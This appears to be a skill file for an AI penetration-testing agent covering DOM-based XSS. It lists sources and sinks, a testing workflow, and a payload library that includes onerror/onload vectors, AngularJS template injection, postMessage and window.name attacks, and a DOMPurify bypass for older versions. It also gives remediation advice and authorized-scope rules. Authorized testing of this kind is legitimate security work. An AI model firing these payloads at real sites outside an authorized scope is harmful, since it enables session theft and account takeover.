---
skill: dom-xss
name: DOM-Based Cross-Site Scripting Testing
version: 1.0.0
category: xss
severity: high
owasp: [A03:2021]
cwe: [CWE-79]
tags: [vapt, xss, dom, client-side, javascript]
inputs: [target, endpoints, js_files, sinks, sources]
outputs: [findings.json, poc/, evidence/]
---

# DOM-Based XSS

## Purpose
Detect and confirm XSS where the vulnerability exists entirely in client-side
JavaScript — attacker-controlled *source* flows to a dangerous *sink* without
server involvement.

## When to Use
- SPAs (React, Angular, Vue) that read `location`, `document.referrer`,
  `window.name`, `postMessage`, `localStorage`.
- Endpoints whose HTML is static but JS parses URL fragments/queries.
- Third-party JS libraries with known DOM sinks.
- `#hash`-based routing (`#/search?q=`).
- Any page where JS writes to `innerHTML`, `outerHTML`, `document.write`,
  `eval`, `setTimeout(string)`, `location`, `srcdoc`.

## Preconditions & Signals
- JS reads from a source and passes to a sink.
- URL fragment/query reflected in DOM via JS.
- `postMessage` handler without origin check.
- `window.name` used without validation.
- Client-side routing with attacker-controllable params.

## Agent Workflow
1. **Enumerate JS** — download all JS files, grep for sinks
   (`innerHTML`, `outerHTML`, `document.write`, `eval`, `setTimeout`,
   `setInterval`, `location`, `srcdoc`, `insertAdjacentHTML`, `jQuery.html`,
   `$()`, `.append()`, `.prepend()`, `Function`, `execScript`).
2. **Enumerate sources** — grep for `location`, `location.hash`,
   `location.search`, `location.href`, `document.URL`,
   `document.documentURI`, `document.referrer`, `window.name`,
   `postMessage`, `localStorage`, `sessionStorage`, `cookie`.
3. **Trace data flow** — use a headless browser with taint instrumentation
   (DOM Invader, `dom-tracker`, or manual breakpoints) to follow source → sink.
4. **Craft payload** — place payload in the source (URL fragment, query,
   `postMessage`, `window.name`), observe sink execution.
5. **Confirm execution** — headless browser with DOM instrumentation; detect
   via `window.__xss`, OOB callback, or console log.
6. **Bypass client-side filters** — try encoding, mutation, JS parser quirks.
7. **Evidence** — URL, source, sink, trace, browser evidence, OOB log.

## Payload Library

**`location.hash` → `innerHTML`**
```
#<img src=x onerror=alert(1)>
#<svg onload=alert(1)>
```

**`location.search` → `innerHTML`**
```
?q=<img src=x onerror=alert(1)>
?q=<svg onload=alert(1)>
```

**`document.referrer` → `innerHTML`**
```
Referer: https://evil.example/<img src=x onerror=alert(1)>
```

**`window.name` → `innerHTML`**
```html
<script>window.name='<img src=x onerror=alert(1)>';location='https://target/';</script>
```

**`postMessage` → `innerHTML` (no origin check)**
```html
<iframe src="https://target/page" onload="this.contentWindow.postMessage('<img src=x onerror=alert(1)>','*')"></iframe>
```

**`location.href` → `eval` / `Function`**
```
javascript:alert(1)
data:text/html,<script>alert(1)</script>
```

**`location.href` → `setTimeout(string)`**
```
?x=alert(1)
```

**`jQuery.html()` / `.append()`**
```html
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
```

**Angular template injection (if AngularJS)**
```
{{constructor.constructor('alert(1)')()}}
{{$on.constructor('alert(1)')()}}
```

**React `dangerouslySetInnerHTML`**
```html
<img src=x onerror=alert(1)>
```

**DOMPurify bypass (older versions)**
```html
<svg><a><animate attributeName=href values=javascript:alert(1) /><text x=20 y=20>click</text></a></svg>
```

**Fragment-based routing**
```
#/search?q=<img src=x onerror=alert(1)>
#<script>alert(1)</script>
```

## Detection & Validation
| Signal | Meaning |
|---|---|
| Sink executes payload from source | DOM XSS confirmed |
| `window.__xss` set | Confirmed |
| OOB callback from headless browser | Confirmed |
| Source flows to sink in trace | Confirmed (potential) |
| Payload reflected in DOM but sanitised | Not XSS |

## False Positives
- Sink receives sanitised data.
- Source not attacker-controllable.
- CSP blocks inline execution (still hardening issue).
- Payload executes in a sandboxed iframe without escape.

## Tooling
`Burp Suite` (DOM Invader), `Chrome DevTools` (DOM breakpoints),
`Playwright`/`Puppeteer`, `dom-tracker`, `DOM Invader`, `JavaScript
Deobfuscator`, `semgrep` (source→sink rules), `nuclei -t xss`.

## Reporting
Page URL, source, sink, data-flow trace, payload, browser evidence,
impact (session theft, account takeover), CVSS.

## Remediation
- Use safe DOM APIs (`textContent`, `createElement`, `setAttribute`).
- Avoid `innerHTML`/`outerHTML`/`document.write` with untrusted data.
- Use `DOMPurify` for HTML.
- Validate `postMessage` origin.
- Avoid `eval`, `Function`, `setTimeout(string)`.
- CSP with `script-src 'self'` and nonces.
- Trusted Types.

## Safety & Rules
- Authorized scope only.
- Use `alert(document.domain)` or OOB exfil with canary.
- Do not exfiltrate real cookies.
- Use headless browser with clean profile; clear storage after tests.
- Log every navigation and payload.

## References
- OWASP: "DOM-based XSS"
- CWE-79
- PortSwigger: "DOM-based XSS"
- Google: "DOM XSS sources and sinks"